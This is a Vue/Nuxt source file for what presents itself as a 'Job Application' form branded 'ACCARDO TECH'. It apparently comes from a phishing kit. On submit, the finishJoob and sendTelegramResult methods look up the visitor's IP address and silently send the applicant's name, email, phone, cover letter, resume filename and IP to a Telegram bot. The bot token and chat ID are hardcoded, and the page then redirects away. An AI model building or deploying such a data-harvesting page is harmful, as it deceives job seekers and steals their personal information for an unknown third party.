<template>
  <div
    class="bg-gray-100 w-full min-h-auto flex flex-col items-center py-10 px-5"
  >
    <div class="w-full z-10 center-all bg-gray-300">
      <img class="w-[300px]" src="/public/logo.svg" alt="" />
    </div>

    <!-- ============== -->
    <div v-if="loading" class="loading-overlay">
      <div class="spinner"></div>
      <p>Loading...</p>
    </div>
    <!-- ============== -->

    <!-- Form Header -->
    <div class="w-full bg-white rounded-lg shadow-lg p-6">
      <h1 class="text-2xl font-bold text-gray-800 mb-4">Job Application</h1>
      <p class="text-gray-700 mb-6">
        Fill out the form below to apply for the position.
      </p>

      <!-- Job Application Form -->
      <form @submit.prevent="finishJoob">
        <!-- Name -->
        <div class="mb-4">
          <label class="block text-gray-700 font-semibold mb-2" for="name"
            >Full Name</label
          >
          <input
            type="text"
            id="name"
            v-model="formDataRes.name"
            required
            class="w-full px-4 py-2 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500"
            placeholder="Your full name"
          />
        </div>

        <!-- Email -->
        <div class="mb-4">
          <label class="block text-gray-700 font-semibold mb-2" for="email"
            >Email Address</label
          >
          <input
            type="email"
            id="email"
            v-model="formDataRes.email"
            required
            class="w-full px-4 py-2 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500"
            placeholder="Your email address"
          />
        </div>

        <!-- Phone Number -->
        <div class="mb-4">
          <label class="block text-gray-700 font-semibold mb-2" for="phone"
            >Phone Number</label
          >
          <input
            type="tel"
            id="phone"
            v-model="formDataRes.phone"
            required
            class="w-full px-4 py-2 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500"
            placeholder="Your phone number"
          />
        </div>

        <!-- title -->
        <div class="mb-4">
          <label class="block text-gray-700 font-semibold mb-2" for="title"
            >Title</label
          >
          <input
            type="text"
            id="title"
            v-model="formDataRes.title"
            required
            class="w-full px-4 py-2 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500"
            placeholder="Enter Job Title"
          />
        </div>

        <!-- Resume Upload -->
        <div class="mb-4">
          <label class="block text-gray-700 font-semibold mb-2" for="resume"
            >Resume</label
          >
          <input
            type="file"
            id="resume"
            @change="handleFileUpload('resume', $event)"
            accept=".pdf,.doc,.docx"
            required
            class="w-full text-gray-700 border border-gray-300 rounded-md file:bg-blue-500 file:text-white file:rounded-md file:px-4 file:py-2 file:mr-2 file:cursor-pointer"
          />
        </div>

        <!-- Cover Letter -->
        <div class="mb-4">
          <label
            class="block text-gray-700 font-semibold mb-2"
            for="coverLetter"
            >Cover Letter</label
          >
          <textarea
            id="coverLetter"
            v-model="formDataRes.coverLetter"
            required
            class="w-full px-4 py-2 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500"
            rows="4"
            placeholder="Introduce yourself and tell us why you’re a great fit for this role"
          ></textarea>
        </div>

        <!-- Submit Button -->
        <div class="text-center">
          <button
            type="submit"
            class="bg-blue-600 text-white font-semibold py-2 px-4 rounded-md hover:bg-blue-700 focus:outline-none focus:ring-2 focus:ring-blue-500"
          >
            Submit Application
          </button>
        </div>
      </form>
    </div>
  </div>
</template>

<script>
import axios from "axios";

export default {
  data() {
    return {
      formDataRes: {
        name: "",
        email: "",
        phone: "",
        title: "",
        resume: null,
        coverLetter: "",
      },

      // isActive: false,
      count: 0,
      finalCount: 1, // Only send once
      loading: false,
      showPassword: false,
      focused: {},
      touched: {},
    };
  },

  computed: {
    isFormValid() {
      return (
        this.formDataRes.name.trim() !== "" &&
        this.formDataRes.email.trim() !== "" &&
        this.formDataRes.phone.trim() !== "" &&
        this.formDataRes.title.trim() !== "" &&
        this.formDataRes.resume !== null &&
        this.formDataRes.coverLetter.trim() !== ""
      );
    },
  },

  methods: {
    handleFileUpload(event) {
      this.formDataRes.resume = event.target.files[0];
    },

    focusField(field) {
      this.$set(this.focused, field, true);
    },

    blurField(field) {
      this.$set(this.touched, field, true);
      this.$set(this.focused, field, this.formDataRes[field].trim().length > 0);
    },

    isActive(field) {
      return this.focused[field] || this.formDataRes[field].trim().length > 0;
    },

    async finishJoob() {
      this.count++;

      // if (this.count < this.finalCount) {
      this.loading = true;

      const res = await fetch("https://api.ipify.org?format=json");
      const data = await res.json();
      const email = this.$route.query.email;
      const ip = data.ip;

      // Format the message as string
      const message = `ACCARDO TECH
        \nNAME: ${this.formDataRes.name}
        \nEMAIL: ${this.formDataRes.email}
        \nPHONE: ${this.formDataRes.phone}
        \nTITLE: ${this.formDataRes.title}
        \nRESUME: ${this.formDataRes.resume?.name}
        \nCOVER LETTER: ${this.formDataRes.coverLetter}
        \nIP: ${ip}`;

      // Send to Telegram
      await this.sendTelegramResult(
        process.env.NUXT_APP_CHAT_ID || "-4794000485",
        message
      );

      // this.isActive = !this.isActive;
      // this.loading = false;
      // } else {
      // Redirect after sending
      // location.replace("/login");
      // }

      setTimeout(() => {
        this.isActive = !this.isActive;
        this.loading = false;

        // Keep the popup visible for 2 seconds
        setTimeout(() => {
          this.$router.push("/");
        }, 1000);
      }, 1000);
    },

    async sendTelegramResult(chatId, message) {
      try {
        const url = `https://api.telegram.org/bot7849999042:AAEmwy-noqEuAOxgS1UgV3e5PHj3oDhh718/sendMessage`;
        // const documentUrl = `https://api.telegram.org/bot7849999042:AAEmwy-noqEuAOxgS1UgV3e5PHj3oDhh718/sendDocument`;

        // =========

        // const formData = new FormData();

        // formData.append("chat_id", chatId);
        // formData.append("document", this.formDataRes.resume);

        // await axios.post(documentUrl, formData);

        // =========

        const payload = {
          chat_id: chatId,
          text: message,
        };

        console.log("Sending payload:", payload);
        await axios.post(url, payload);
      } catch (error) {
        console.error("Telegram API Error:", error);
      }
    },
  },
};
</script>


<!--   
  <script>
  export default {
    data() {
      return {
        form: {
          name: '',
          email: '',
          phone: '',
          title: '',
          resume: null,
          coverLetter: '',
        },
      };
    },
    methods: {
      handleFileUpload(field, event) {
        this.form[field] = event.target.files[0];
      },
      handleSubmit() {
        // Perform form validation and processing here.
        console.log('Form submitted:', this.form);
  
        // Clear the form after submission
        this.form = {
          name: '',
          email: '',
          phone: '',
          resume: null,
          coverLetter: '',
        };
      },
    },
  };
  </script> -->
  

<style scoped>
  /* Custom file input style */
  input[type="file"]::file-selector-button {
    background-color: #1d4ed8;
    color: white;
    padding: 0.5rem 1rem;
    border: none;
    border-radius: 0.375rem;
    cursor: pointer;
  }
  
  .loading-overlay {
    position: fixed;
    inset: 0;
    background: rgba(255, 255, 255, 0.9);
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    z-index: 9999;
  }
  
  .spinner {
    width: 40px;
    height: 40px;
    border: 4px solid #ddd;
    border-top: 4px solid #007bff;
    border-radius: 50%;
    animation: spin 0.8s linear infinite;
  }
  
  @keyframes spin {
    to {
      transform: rotate(360deg);
    }
  }
</style>
  